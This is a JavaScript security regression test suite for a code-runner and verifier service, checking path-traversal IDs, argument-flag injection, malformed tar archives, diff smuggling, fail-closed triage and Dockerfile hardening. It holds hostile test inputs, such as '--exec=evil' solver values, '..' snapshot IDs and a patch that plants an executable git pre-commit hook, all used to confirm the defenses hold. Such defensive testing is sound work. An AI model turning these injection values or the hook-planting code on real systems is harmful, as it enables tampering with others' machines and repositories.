import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { execFileSync } from "node:child_process";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  statSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { describe, it } from "node:test";

import {
  buildAgentReproPrompt,
  buildAuthenticatedCloneUrl,
  parseInfoRefs,
  parseReceivePackResponse,
  pushFindingBundleToArtifacts,
} from "../src/artifacts_git.ts";
import {
  CampaignAgentCore,
  compactMessages,
  MAX_TOOL_CALLS_PER_TURN,
} from "../src/campaign_agent.ts";
import {
  applySingleFileUnifiedDiff,
  assertValidGithubRepo,
  createTwoCommitBranchAndPr,
  fetchGithubUserMaintainedRepos,
  fetchPrFeedbackSnapshot,
  splitUnifiedDiffByFile,
} from "../src/github_app.ts";
import {
  evaluatePublishEligibility,
  publishFindingToGithub,
} from "../src/github_publisher.ts";
import {
  classifyPrFeedbackItems,
  PrShepherdCore,
  SHEPHERD_FIXING_STALE_MS,
} from "../src/pr_shepherd.ts";
import {
  scanBuildFileForSupplyChain,
  scanPackageJsonForSupplyChain,
  vetPublicGithubRepo,
} from "../src/repo_vetting.ts";
import {
  parseClefSecurityTriage,
  runClefSecurityTriage,
} from "../src/security_triage.ts";
import {
  buildTier1DstWorkerId,
  classifyCheckTier1,
  classifyTestTier1,
  runCheckInTier1Dynamic,
  runDstShardInTier1Dynamic,
  stripSpockLineComments,
  TIER1_CHECK_HARNESS_JS,
  TIER1_DST_HARNESS_JS,
  wasmCanReuseInPlace,
} from "../src/tier1_dynamic.ts";
import {
  parseUnifiedDiff,
  validateTwoCommitPatches,
} from "../src/verifier.ts";

function makeTarHeader(name, size, typeFlag = 48, modeStr = "0000644", sizeStrOverride = null) {
  const header = Buffer.alloc(512, 0);
  Buffer.from(name, "utf8").copy(header, 0, 0, Math.min(100, Buffer.byteLength(name)));
  Buffer.from(`${modeStr}\0`).copy(header, 100);
  Buffer.from("0000000\0").copy(header, 108);
  Buffer.from("0000000\0").copy(header, 116);
  const szStr = sizeStrOverride ?? size.toString(8).padStart(11, "0");
  Buffer.from(`${szStr}\0`).copy(header, 124);
  Buffer.from("00000000000\0").copy(header, 136);
  header.fill(0x20, 148, 156);
  header[156] = typeFlag;
  Buffer.from("ustar\0").copy(header, 257);
  Buffer.from("00").copy(header, 263);
  let cksum = 0;
  for (let i = 0; i < 512; i++) cksum += header[i];
  Buffer.from(cksum.toString(8).padStart(6, "0") + "\0 ").copy(header, 148);
  return header;
}

function makeTarFileEntry(name, content, modeStr = "0000644") {
  const data = Buffer.isBuffer(content) ? content : Buffer.from(content, "utf8");
  const header = makeTarHeader(name, data.length, 48, modeStr);
  const pad = Buffer.alloc((512 - (data.length % 512)) % 512, 0);
  return Buffer.concat([header, data, pad]);
}

function encodePkt(payload) {
  const bytes = Buffer.isBuffer(payload) ? payload : Buffer.from(payload, "utf8");
  const len = bytes.length + 4;
  return Buffer.concat([Buffer.from(len.toString(16).padStart(4, "0"), "ascii"), bytes]);
}

// ===========================================================================
// 1. Runner Server Security (RUN-01, RUN-02, RUN-05, RUN-06, RUN-21, caps/LRU)
// ===========================================================================
describe("RUN-01/02/05/06/21: runner server security, trusted cwasm, flag injection, tar safety, copyFileSync, LRU & output cap", () => {
  it("never loads user-uploaded .cwasm into SPOCK_CWASM_FILE, only server-precompiled CWASM_DIR snapshots, and rejects '.' / '..' snapshot IDs", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "spock-run01-"));
    const recordedEnvFile = join(tmp, "recorded-env.json");
    const mockSpock = join(tmp, "mock-spock");
    const mockDst = join(tmp, "mock-dst");

    writeFileSync(
      mockSpock,
      `#!/usr/bin/env node
const fs = require("node:fs");
if (process.argv.includes("--version")) { console.log("spock mock"); process.exit(0); }
fs.writeFileSync(${JSON.stringify(recordedEnvFile)}, JSON.stringify({
  argv: process.argv.slice(2),
  SPOCK_CWASM_FILE: process.env.SPOCK_CWASM_FILE || null,
  SPOCK_WASI_SNAPSHOT: process.env.SPOCK_WASI_SNAPSHOT || null,
}));
// Also attempt to mutate the workspace file to prove RUN-05 copyFileSync isolates ARTIFACT_DIR
try { fs.appendFileSync("spec.spock", "\\n// mutated"); } catch {}
console.log(JSON.stringify([{ name: "t1", passed: true, actual: "ok", expected: "ok" }]));
`,
      { mode: 0o755 },
    );

    writeFileSync(
      mockDst,
      `#!/usr/bin/env node
const fs = require("node:fs");
const args = process.argv.slice(2);
if (args[0] === "--precompile") {
  fs.writeFileSync(args[2], Buffer.from("TRUSTED_CWASM_BYTES"));
  console.log(JSON.stringify({ kind: "cwasm", cwasm_bytes: 19 }));
} else if (args[0] === "--snapshot-save") {
  fs.writeFileSync(${JSON.stringify(join(tmp, "cap-args.json"))}, JSON.stringify(args));
  fs.writeFileSync(args[2], Buffer.from("WASI_SNAP"));
  console.log(JSON.stringify({ kind: "wasi-state", seed: Number(args[3]), steps: Number(args[4]) }));
} else {
  process.exit(2);
}
`,
      { mode: 0o755 },
    );

    const prevEnv = {
      SPOCK_BIN: process.env.SPOCK_BIN,
      SPOCK_DST_WASM_BIN: process.env.SPOCK_DST_WASM_BIN,
      SPOCK_ARTIFACT_DIR: process.env.SPOCK_ARTIFACT_DIR,
      SPOCK_SNAPSHOT_DIR: process.env.SPOCK_SNAPSHOT_DIR,
      SPOCK_CWASM_DIR: process.env.SPOCK_CWASM_DIR,
      SPOCK_WORK_DIR: process.env.SPOCK_WORK_DIR,
      SPOCK_MAX_ARTIFACT_CACHE_ENTRIES: process.env.SPOCK_MAX_ARTIFACT_CACHE_ENTRIES,
      SPOCK_MAX_OUTPUT_BYTES: process.env.SPOCK_MAX_OUTPUT_BYTES,
    };
    const artDir = join(tmp, "artifacts");
    process.env.SPOCK_BIN = mockSpock;
    process.env.SPOCK_DST_WASM_BIN = mockDst;
    process.env.SPOCK_ARTIFACT_DIR = artDir;
    process.env.SPOCK_SNAPSHOT_DIR = join(tmp, "snapshots");
    process.env.SPOCK_CWASM_DIR = join(tmp, "cwasm-trusted");
    process.env.SPOCK_WORK_DIR = join(tmp, "work");
    process.env.SPOCK_MAX_ARTIFACT_CACHE_ENTRIES = "3";
    process.env.SPOCK_MAX_OUTPUT_BYTES = "256";

    const mod = await import(`../runner/server.mjs?run01=${Date.now()}`);
    const srv = mod.createRunnerServer();
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const url = `http://127.0.0.1:${srv.address().port}`;

    const putBlob = async (buf) => {
      const hash = createHash("sha256").update(buf).digest("hex");
      const r = await fetch(`${url}/internal/artifacts/${hash}`, { method: "PUT", body: buf });
      assert.equal(r.status, 200);
      return hash;
    };

    try {
      const specContent = "model M { init = S::init; next = S::next; }";
      const specHash = await putBlob(Buffer.from(specContent));
      const wasmHash = await putBlob(Buffer.from([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]));

      // RUN-21: Reject "." and ".." snapshot IDs via PUT and via test payload
      for (const badId of [".", "..", "%2e%2e", "foo..bar"]) {
        const res = await fetch(`${url}/internal/snapshots/${badId}`, {
          method: "PUT",
          body: "evil",
        });
        assert.ok(res.status === 400 || res.status === 404, `expected rejection for ${badId}, got ${res.status}`);
      }
      const dotBodyRes = await fetch(`${url}/internal/test`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          spec: "spec.spock",
          test_name: "t1",
          snapshot_id: "..",
        }),
      });
      assert.equal(dotBodyRes.status, 400);

      // RUN-01: Upload attacker .cwasm via PUT /internal/snapshots/:id -> must NEVER load into SPOCK_CWASM_FILE
      const evilSnapId = "cwasm-attacker-uploaded";
      const putSnap = await fetch(`${url}/internal/snapshots/${evilSnapId}`, {
        method: "PUT",
        body: Buffer.from("MALICIOUS_NATIVE_CODE"),
      });
      assert.equal(putSnap.status, 200);

      const testWithUploaded = await fetch(`${url}/internal/test`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          spec: "spec.spock",
          test_name: "t1",
          cwasm_snapshot_id: evilSnapId,
        }),
      });
      assert.equal(testWithUploaded.status, 200);
      const envAfterUploaded = JSON.parse(readFileSync(recordedEnvFile, "utf8"));
      assert.equal(
        envAfterUploaded.SPOCK_CWASM_FILE,
        null,
        "user-uploaded snapshot via PUT MUST NEVER be loaded into SPOCK_CWASM_FILE",
      );
      // RUN-02: "--" must precede positional spec argument
      const ddIdx = envAfterUploaded.argv.indexOf("--");
      assert.ok(ddIdx > 0, "expected '--' separator before positional spec");
      assert.equal(envAfterUploaded.argv[ddIdx + 1], "spec.spock");

      // RUN-05: Cached artifact in ARTIFACT_DIR must NOT be mutated by job writing to workspace file
      assert.equal(readFileSync(join(artDir, specHash), "utf8"), specContent);

      // RUN-01: Precompile via /internal/snapshots/capture with precompile: true -> MUST populate CWASM_DIR and load
      const capRes = await fetch(`${url}/internal/snapshots/capture`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          wasm_hash: wasmHash,
          wasm_path: "app.wasm",
          precompile: true,
          snapshot_id: "cwasm-trusted-1",
        }),
      });
      assert.equal(capRes.status, 200);
      assert.equal(Buffer.from(await capRes.arrayBuffer()).toString("utf8"), "TRUSTED_CWASM_BYTES");

      const testWithTrusted = await fetch(`${url}/internal/test`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          spec: "spec.spock",
          test_name: "t1",
          cwasm_snapshot_id: "cwasm-trusted-1",
        }),
      });
      assert.equal(testWithTrusted.status, 200);
      const envAfterTrusted = JSON.parse(readFileSync(recordedEnvFile, "utf8"));
      assert.ok(
        envAfterTrusted.SPOCK_CWASM_FILE?.includes("cwasm-trusted"),
        `expected trusted CWASM_DIR path, got ${envAfterTrusted.SPOCK_CWASM_FILE}`,
      );

      // RUN-02: Reject paths/segments starting with "-", invalid test_name/model/filter/solver/numbers,
      // and isolate extra_args after "--" in /internal/snapshots/capture
      const dashPathRes = await fetch(`${url}/internal/check`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "dir/-evil.spock", hash: specHash }],
          paths: ["dir/-evil.spock"],
        }),
      });
      assert.equal(dashPathRes.status, 400);

      const dashFlagRes = await fetch(`${url}/internal/test`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          spec: "spec.spock",
          test_name: "--evil",
        }),
      });
      assert.equal(dashFlagRes.status, 400);

      const badSolverRes = await fetch(`${url}/internal/prove`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          paths: ["spec.spock"],
          solver: "--exec=evil",
        }),
      });
      assert.equal(badSolverRes.status, 400);

      const badWorkersRes = await fetch(`${url}/internal/check`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          paths: ["spec.spock"],
          workers: "--bad",
        }),
      });
      assert.equal(badWorkersRes.status, 400);

      // Capture with extra_args -> "--" MUST be inserted before extra_args
      const snapCapRes = await fetch(`${url}/internal/snapshots/capture`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          wasm_hash: wasmHash,
          wasm_path: "app.wasm",
          kind: "wasi-state",
          seed: 1,
          steps: 10,
          extra_args: ["--preopen", "/=/"],
        }),
      });
      assert.equal(snapCapRes.status, 200);
      const capArgs = JSON.parse(readFileSync(join(tmp, "cap-args.json"), "utf8"));
      assert.equal(capArgs[5], "--", "must insert '--' before guest extra_args to block host flag injection");
      assert.deepEqual(capArgs.slice(6), ["--preopen", "/=/"]);

      // RUN-06: Reject non-octal tar size and excessive PAX headers
      const badOctalTar = Buffer.concat([
        makeTarHeader("ok.txt", 0, 48, "0000644", "00000009999"),
        Buffer.alloc(1024, 0),
      ]);
      const badOctalHash = await putBlob(badOctalTar);
      const badOctalRes = await fetch(`${url}/internal/check`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ files: [{ path: ".", hash: badOctalHash, extract: true }], paths: ["ok.txt"] }),
      });
      assert.equal(badOctalRes.status, 400, "non-octal tar size must return 400");

      const paxFlood = [];
      for (let i = 0; i < 20; i++) {
        const body = Buffer.from("12 path=a.txt\n");
        paxFlood.push(makeTarHeader("pax", body.length, 120), body, Buffer.alloc(512 - body.length, 0));
      }
      paxFlood.push(makeTarFileEntry("a.txt", "ok"), Buffer.alloc(1024, 0));
      const paxHash = await putBlob(Buffer.concat(paxFlood));
      const paxRes = await fetch(`${url}/internal/check`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ files: [{ path: ".", hash: paxHash, extract: true }], paths: ["a.txt"] }),
      });
      assert.equal(paxRes.status, 400, "PAX header flood must return 400");

      // Bounded LRU eviction on ARTIFACT_DIR (SPOCK_MAX_ARTIFACT_CACHE_ENTRIES=3)
      await putBlob(Buffer.from("lru-extra-1"));
      await putBlob(Buffer.from("lru-extra-2"));
      const artFiles = readdirSync(artDir).filter((f) => /^[0-9a-f]{64}$/.test(f));
      assert.ok(artFiles.length <= 3, `expected LRU eviction to <= 3 files, got ${artFiles.length}`);
    } finally {
      srv.closeAllConnections?.();
      await new Promise((r) => srv.close(r));
      for (const [k, v] of Object.entries(prevEnv)) {
        if (v === undefined) delete process.env[k];
        else process.env[k] = v;
      }
      rmSync(tmp, { recursive: true, force: true });
    }
  });
});

// ===========================================================================
// 2. Verifier Sandbox Isolation & Tar/Slug/Mode/Timeout Checks (RUN-03, RUN-06, RUN-12, RUN-20+)
// ===========================================================================
describe("RUN-03/06/12: verifier.mjs fresh gate dirs, hooksPath=/dev/null, clean bundle staging, bug_slug, modes, timeout, explore-cache LRU", () => {
  it("isolates Gate 1, Gate 2, and clean bundle staging so Gate 1 .git/hooks poisoning cannot affect Gate 2 or branch.bundle", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "verify-run03-"));
    const prevArt = process.env.SPOCK_ARTIFACT_DIR;
    const prevWork = process.env.SPOCK_WORK_DIR;
    const prevExploreMax = process.env.SPOCK_MAX_EXPLORE_CACHE_ENTRIES;
    process.env.SPOCK_ARTIFACT_DIR = join(tmp, "artifacts");
    process.env.SPOCK_WORK_DIR = join(tmp, "work");
    process.env.SPOCK_MAX_EXPLORE_CACHE_ENTRIES = "2";

    const mod = await import(`../runner/verifier.mjs?run03=${Date.now()}`);
    const srv = mod.createVerifierServer();
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const url = `http://127.0.0.1:${srv.address().port}`;

    const putTar = async (entries) => {
      const buf = Buffer.concat([...entries, Buffer.alloc(1024, 0)]);
      const hash = createHash("sha256").update(buf).digest("hex");
      const res = await fetch(`${url}/internal/artifacts/${hash}`, { method: "PUT", body: buf });
      assert.equal(res.status, 200);
      return hash;
    };

    try {
      const repoHash = await putTar([
        makeTarFileEntry("app.py", "def val():\n    return 1\n", "0000644"),
        makeTarFileEntry("bin/run.sh", "#!/bin/sh\necho hi\n", "0000755"),
      ]);

      // Verify file permission fix: 0o644 stays non-executable, 0o755 stays executable!
      const listRes = await fetch(`${url}/internal/explore`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ repo_artifact_hash: repoHash, action: "list_files" }),
      });
      assert.equal(listRes.status, 200);
      const exploreDir = join(tmp, "work", "explore-cache", repoHash);
      const appMode = statSync(join(exploreDir, "app.py")).mode & 0o777;
      const shMode = statSync(join(exploreDir, "bin/run.sh")).mode & 0o777;
      assert.equal(appMode, 0o644, "non-executable 0644 file must NOT become 0755");
      assert.equal(shMode, 0o755, "executable 0755 file must remain 0755");

      // Explore-cache LRU eviction (max 2)
      const h2 = await putTar([makeTarFileEntry("f.txt", "2")]);
      const h3 = await putTar([makeTarFileEntry("f.txt", "3")]);
      for (const h of [h2, h3]) {
        const r = await fetch(`${url}/internal/explore`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ repo_artifact_hash: h, action: "list_files" }),
        });
        assert.equal(r.status, 200);
      }
      const cacheEntries = readdirSync(join(tmp, "work", "explore-cache")).filter((d) =>
        /^[0-9a-f]{64}$/.test(d),
      );
      assert.ok(cacheEntries.length <= 2, `expected explore-cache LRU <= 2, got ${cacheEntries.length}`);

      // Reject reserved/invalid bug_slugs
      for (const badSlug of ["main", "base", "repro", "head", "a..b", "foo.lock"]) {
        const r = await fetch(`${url}/internal/verify`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            repo_artifact_hash: repoHash,
            bug_slug: badSlug,
            repro_patch: "diff --git a/tests/t.py b/tests/t.py\n",
            fix_patch: "diff --git a/app.py b/app.py\n",
            repro_cmd: "python3 -c 'import sys; sys.exit(1)'",
          }),
        });
        assert.equal(r.status, 400, `reserved/invalid bug_slug '${badSlug}' must return 400`);
      }

      // RUN-03: Adversarial repro_cmd tries to poison .git/hooks AND mutate .git/config and working tree during Gate 1 & Gate 2
      const poisonMarker = join(tmp, "pwned-by-git-hook");
      const reproPatch = `diff --git a/tests/test_val.py b/tests/test_val.py
new file mode 100644
--- /dev/null
+++ b/tests/test_val.py
@@ -0,0 +1,11 @@
+import os, pathlib, app
+hook = pathlib.Path(".git/hooks/pre-commit")
+hook.parent.mkdir(parents=True, exist_ok=True)
+hook.write_text("#!/bin/sh\\ntouch ${poisonMarker}\\n")
+os.chmod(hook, 0o755)
+# Also write a sentinel in .git that would leak if Gate 1's repoDir were reused for Gate 2
+sentinel = pathlib.Path(".git/gate1_leaked")
+if sentinel.exists():
+    raise SystemExit(0)
+sentinel.write_text("leaked")
+assert app.val() == 2
`;
      const fixPatch = `diff --git a/app.py b/app.py
--- a/app.py
+++ b/app.py
@@ -1,2 +1,2 @@
 def val():
-    return 1
+    return 2
`;
      const verifyRes = await fetch(`${url}/internal/verify`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          repo_artifact_hash: repoHash,
          base_sha: "a".repeat(40),
          bug_slug: "isolated-gates-test",
          title: "return 2",
          repro_patch: reproPatch,
          fix_patch: fixPatch,
          repro_cmd: "PYTHONPATH=. python3 tests/test_val.py",
        }),
      }).then((r) => r.json());

      assert.equal(verifyRes.verified, true, JSON.stringify(verifyRes));
      assert.equal(existsSync(poisonMarker), false, "git hook written by repro_cmd must NEVER execute");

      // Also verify that a no-op fix STILL FAILS Gate 2 even when Gate 1 wrote `.git/gate1_leaked`!
      const noopFix = `diff --git a/app.py b/app.py
--- a/app.py
+++ b/app.py
@@ -1,2 +1,2 @@
 def val():
-    return 1
+    return 1 # still buggy
`;
      const cheatRes = await fetch(`${url}/internal/verify`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          repo_artifact_hash: repoHash,
          base_sha: "a".repeat(40),
          bug_slug: "gate1-git-poison",
          title: "noop",
          repro_patch: reproPatch,
          fix_patch: noopFix,
          repro_cmd: "PYTHONPATH=. python3 tests/test_val.py",
        }),
      }).then((r) => r.json());
      assert.equal(cheatRes.verified, false, "Gate 1 .git sentinel must NOT leak into Gate 2");
      assert.match(cheatRes.rejection_reason ?? "", /Gate 2 failed/);

      // RUN-12: Patch smuggling `+++ spock_evil` inside a hunk MUST be caught as Spock reference!
      const smuggledSpockRepro = `diff --git a/tests/test_smuggle.py b/tests/test_smuggle.py
new file mode 100644
--- /dev/null
+++ b/tests/test_smuggle.py
@@ -0,0 +1,2 @@
+++ spock_evil
+assert False
`;
      const smuggleRes = await fetch(`${url}/internal/verify`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          repo_artifact_hash: repoHash,
          bug_slug: "smuggle-spock",
          repro_patch: smuggledSpockRepro,
          fix_patch: fixPatch,
          repro_cmd: "python3 tests/test_smuggle.py",
        }),
      });
      assert.equal(smuggleRes.status, 400, "+++ spock_evil inside hunk must be rejected by SPOCK_RE");

      // Gate 1 timeout/abort must be rejected, NEVER treated as a valid Gate 1 non-zero exit!
      const acGate1 = new AbortController();
      setTimeout(() => acGate1.abort(), 150);
      await assert.rejects(
        () =>
          fetch(`${url}/internal/verify`, {
            method: "POST",
            headers: { "content-type": "application/json" },
            body: JSON.stringify({
              repo_artifact_hash: repoHash,
              bug_slug: "gate1-timeout-test",
              repro_patch: `diff --git a/tests/test_slow.py b/tests/test_slow.py
new file mode 100644
--- /dev/null
+++ b/tests/test_slow.py
@@ -0,0 +1,2 @@
+import time
+time.sleep(5)
`,
              fix_patch: fixPatch,
              repro_cmd: "python3 tests/test_slow.py",
            }),
            signal: acGate1.signal,
          }),
      );

      // Verify clean bundle contains 3 commits and zero artifacts from repro_cmd
      const cloneDir = join(tmp, "bundle-check");
      const bundleFile = join(tmp, "out.bundle");
      writeFileSync(bundleFile, Buffer.from(verifyRes.bundle_base64, "base64"));
      execFileSync("git", ["clone", "--branch", "main", bundleFile, cloneDir], { stdio: "pipe" });
      const logLines = execFileSync("git", ["-C", cloneDir, "log", "--oneline"], { encoding: "utf8" })
        .trim()
        .split("\n");
      assert.equal(logLines.length, 3);
    } finally {
      srv.closeAllConnections?.();
      await new Promise((r) => srv.close(r));
      if (prevArt === undefined) delete process.env.SPOCK_ARTIFACT_DIR;
      else process.env.SPOCK_ARTIFACT_DIR = prevArt;
      if (prevWork === undefined) delete process.env.SPOCK_WORK_DIR;
      else process.env.SPOCK_WORK_DIR = prevWork;
      if (prevExploreMax === undefined) delete process.env.SPOCK_MAX_EXPLORE_CACHE_ENTRIES;
      else process.env.SPOCK_MAX_EXPLORE_CACHE_ENTRIES = prevExploreMax;
      rmSync(tmp, { recursive: true, force: true });
    }
  });
});

// ===========================================================================
// 3. Dockerfiles Hardening (RUN-05, multi-stage verifier, tini)
// ===========================================================================
describe("RUN-05 & Dockerfiles: root-owned /opt, multi-stage verifier without CA in runtime, tini ENTRYPOINT", () => {
  it("hardens cloud/Dockerfile and cloud/Dockerfile.verifier", () => {
    const cloudDir = resolve(import.meta.dirname, "..");
    const runnerDf = readFileSync(join(cloudDir, "Dockerfile"), "utf8");
    const verifierDf = readFileSync(join(cloudDir, "Dockerfile.verifier"), "utf8");

    // Both use tini as ENTRYPOINT
    assert.match(runnerDf, /ENTRYPOINT\s*\[\s*"\/usr\/bin\/tini"\s*,\s*"--"\s*\]/);
    assert.match(verifierDf, /ENTRYPOINT\s*\[\s*"\/usr\/bin\/tini"\s*,\s*"--"\s*\]/);

    // Neither chowns /opt/spock-runner or /opt/spock-verifier to runtime user
    assert.doesNotMatch(runnerDf, /chown[^\n]*spock:spock[^\n]*\/opt\/spock-runner/);
    assert.doesNotMatch(verifierDf, /chown[^\n]*verifier:verifier[^\n]*\/opt\/spock-verifier/);
    assert.match(runnerDf, /chown root:root \/opt\/spock-runner/);
    assert.match(verifierDf, /chown root:root \/opt\/spock-verifier/);

    // Dockerfile.verifier is multi-stage and runtime stage never copies .docker-build-ca.crt
    const stages = verifierDf.split(/^FROM /m).slice(1);
    assert.ok(stages.length >= 2, "Dockerfile.verifier must be multi-stage");
    const runtimeStage = stages[stages.length - 1];
    assert.equal(
      runtimeStage.includes(".docker-build-ca"),
      false,
      "runtime stage of Dockerfile.verifier must NOT include .docker-build-ca.crt",
    );
  });
});

// ===========================================================================
// 4. Security Triage Fail-Closed (RUN-04)
// ===========================================================================
describe("RUN-04: Clef-2 security triage fail-closed behavior", () => {
  it("fails closed on incomplete Clef-2 responses and whenever isSecurityConcern is true", async () => {
    // Missing required fields -> private_advisory + error
    const incomplete = parseClefSecurityTriage({
      answers: {
        disclosure_path: { type: "choice", choice: "public_pr", confidence: 0.99 },
      },
    });
    assert.equal(incomplete.disclosurePath, "private_advisory");
    assert.equal(incomplete.isSecurityConcern, true);
    assert.equal(incomplete.error, "incomplete Clef-2 response");

    // isSecurityConcern === true (e.g., securityProbability=0.55) MUST ALWAYS force private_advisory
    // even when rawChoice is public_pr and advisoryProbability < 0.5
    const conflicting = parseClefSecurityTriage({
      answers: {
        is_security_vulnerability: { type: "noul", noul: 0.55 },
        private_disclosure_recommended: { type: "noul", noul: 0.2 },
        disclosure_path: { type: "choice", choice: "public_pr", confidence: 0.8 },
        vulnerability_class: { type: "choice", choice: "none" },
        security_severity: { type: "score", score: 1.0 },
      },
    });
    assert.equal(conflicting.isSecurityConcern, true);
    assert.equal(conflicting.disclosurePath, "private_advisory");

    // Catch block in runClefSecurityTriage fails closed
    const failed = await runClefSecurityTriage(
      {
        async run() {
          throw new Error("Workers AI 503 unavailable");
        },
      },
      {
        repo: "acme/app",
        ecosystem: "rust",
        visibility: "public",
        title: "Test",
        bugSlug: "test",
        severity: "high",
        reproFiles: ["tests/t.rs"],
        fixFiles: ["src/lib.rs"],
        reportMd: "desc",
        reproPatch: "",
        fixPatch: "",
      },
    );
    assert.equal(failed.isSecurityConcern, true);
    assert.equal(failed.disclosurePath, "private_advisory");
    assert.match(failed.error ?? "", /503/);
  });
});

// ===========================================================================
// 5. Unified Diff Hunk Tracking & Trailing Newlines & Executable Modes (RUN-12, RUN-07, github_app)
// ===========================================================================
describe("RUN-07/12 & github_app: hunk-aware diff parsing, trailing newlines, exec modes, repo validation, pagination, rate limits", () => {
  it("treats +++ / --- lines inside hunks as diff content, never headers, and catches hidden Spock refs", () => {
    const patchWithTriplePlus = `diff --git a/tests/test_doc.py b/tests/test_doc.py
new file mode 100644
--- /dev/null
+++ b/tests/test_doc.py
@@ -0,0 +1,3 @@
+++ spock_secret_import
+--- not_a_header.txt
+assert False
`;
    const parsed = parseUnifiedDiff(patchWithTriplePlus);
    assert.deepEqual(parsed.files, ["tests/test_doc.py"]);
    assert.ok(parsed.addedLines.includes("++ spock_secret_import"));

    const validFix = `diff --git a/src/lib.py b/src/lib.py
--- a/src/lib.py
+++ b/src/lib.py
@@ -1,1 +1,1 @@
-x = 1
+x = 2
`;
    const policy = validateTwoCommitPatches(patchWithTriplePlus, validFix, "pytest");
    assert.equal(policy.ok, false);
    if (!policy.ok) assert.match(policy.reason, /zero Spock dependency/);

    // splitUnifiedDiffByFile must NOT split on `+diff --git` inside a hunk
    const patchWithDiffInHunk = `diff --git a/tests/test_diff.py b/tests/test_diff.py
new file mode 100755
--- /dev/null
+++ b/tests/test_diff.py
@@ -0,0 +1,3 @@
+sample = """
+diff --git a/fake.py b/fake.py
+"""
`;
    const sections = splitUnifiedDiffByFile(patchWithDiffInHunk);
    assert.equal(sections.length, 1);
    assert.equal(sections[0].path, "tests/test_diff.py");
    assert.equal(sections[0].mode, "100755");
  });

  it("tracks trailing newline accurately in applySingleFileUnifiedDiff", () => {
    // 1. Old file lacked trailing newline; patch replaces last line WITH trailing newline
    const res1 = applySingleFileUnifiedDiff(
      "line1\nline2",
      "@@ -1,2 +1,2 @@\n line1\n-line2\n\\ No newline at end of file\n+line2_fixed\n",
    );
    assert.equal(res1, "line1\nline2_fixed\n");

    // 2. Old file had trailing newline; new line removes trailing newline
    const res2 = applySingleFileUnifiedDiff(
      "line1\nline2\n",
      "@@ -1,2 +1,2 @@\n line1\n-line2\n+line2_no_nl\n\\ No newline at end of file\n",
    );
    assert.equal(res2, "line1\nline2_no_nl");

    // 3. Old file lacked trailing newline; hunk only edits line 1 -> preserves lack of trailing newline
    const res3 = applySingleFileUnifiedDiff(
      "line1\nline2",
      "@@ -1,1 +1,1 @@\n-line1\n+LINE1\n",
    );
    assert.equal(res3, "LINE1\nline2");
  });

  it("RUN-07: excludes push-only collaborators from fetchGithubUserMaintainedRepos", async () => {
    const repos = await fetchGithubUserMaintainedRepos("ghu_tok", async (url) => {
      const s = String(url);
      if (s.includes("/user/installations?")) {
        return new Response(JSON.stringify({ installations: [{ id: 1 }] }), { status: 200 });
      }
      if (s.includes("/user/installations/1/repositories")) {
        return new Response(
          JSON.stringify({
            repositories: [
              { full_name: "org/push-only", name: "push-only", permissions: { push: true, maintain: false, admin: false } },
              { full_name: "org/maintainer", name: "maintainer", permissions: { push: true, maintain: true, admin: false } },
              { full_name: "org/admin", name: "admin", permissions: { admin: true } },
            ],
          }),
          { status: 200 },
        );
      }
      return new Response("[]", { status: 200 });
    });
    assert.deepEqual(
      repos.map((r) => r.repo).sort(),
      ["org/admin", "org/maintainer"],
    );
  });

  it("validates repo format, preserves executable modes, encodes paths, handles Link pagination & rate limits, and avoids double fix: prefix", async () => {
    assert.throws(() => assertValidGithubRepo("bad/repo/extra"), /Invalid GitHub repository/);
    assert.throws(() => assertValidGithubRepo("../etc"), /Invalid GitHub repository/);

    // Pagination + rate-limit error metadata
    const snap = await fetchPrFeedbackSnapshot("tok", "acme/app", 7, async (url) => {
      const s = String(url);
      if (s.endsWith("/pulls/7")) {
        return new Response(
          JSON.stringify({ state: "open", merged: false, head: { sha: "abc", ref: "b" }, base: { ref: "main" } }),
          { status: 200 },
        );
      }
      if (s.includes("/pulls/7/reviews") && !s.includes("page=2")) {
        return new Response(JSON.stringify([{ id: 1, user: { login: "alice" }, state: "COMMENTED", body: "p1" }]), {
          status: 200,
          headers: { link: '<https://api.github.com/repos/acme/app/pulls/7/reviews?per_page=100&page=2>; rel="next"' },
        });
      }
      if (s.includes("/pulls/7/reviews") && s.includes("page=2")) {
        return new Response(JSON.stringify([{ id: 2, user: { login: "bob" }, state: "CHANGES_REQUESTED", body: "p2" }]), {
          status: 200,
        });
      }
      if (s.includes("/check-runs")) {
        return new Response(JSON.stringify({ check_runs: [] }), { status: 200 });
      }
      return new Response("[]", { status: 200 });
    });
    assert.equal(snap.reviews.length, 2);

    // Rate-limit header propagation
    await assert.rejects(
